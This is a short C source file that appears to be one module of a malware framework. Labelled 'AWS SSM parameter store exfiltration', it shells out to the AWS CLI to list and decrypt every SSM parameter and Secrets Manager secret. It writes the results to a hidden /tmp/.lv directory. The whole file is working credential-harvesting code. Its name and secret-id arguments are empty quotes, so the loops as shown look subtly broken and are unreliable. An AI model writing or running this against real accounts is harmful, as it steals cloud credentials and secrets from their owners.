/* CLOUD: AWS SSM parameter store exfiltration */
#include "../../include/leviathan.h"
#include "../../include/pal.h"
void plat_ssm(void) {
#ifdef PAL_OS_LINUX
    /* If AWS CLI is available, dump all SSM parameters */
    system("aws ssm describe-parameters --query 'Parameters[].Name' --output text 2>/dev/null | tr '\t' '\n' | while read p; do aws ssm get-parameter --name \"\" --with-decryption --query 'Parameter.Value' --output text 2>/dev/null; done > /tmp/.lv/ssm_dump");
    /* Also try to get secrets manager secrets */
    system("aws secretsmanager list-secrets --query 'SecretList[].Name' --output text 2>/dev/null | tr '\t' '\n' | while read s; do aws secretsmanager get-secret-value --secret-id \"\" --query 'SecretString' --output text 2>/dev/null; done > /tmp/.lv/secrets_dump");
#endif
    g_state.mod_count++;
}
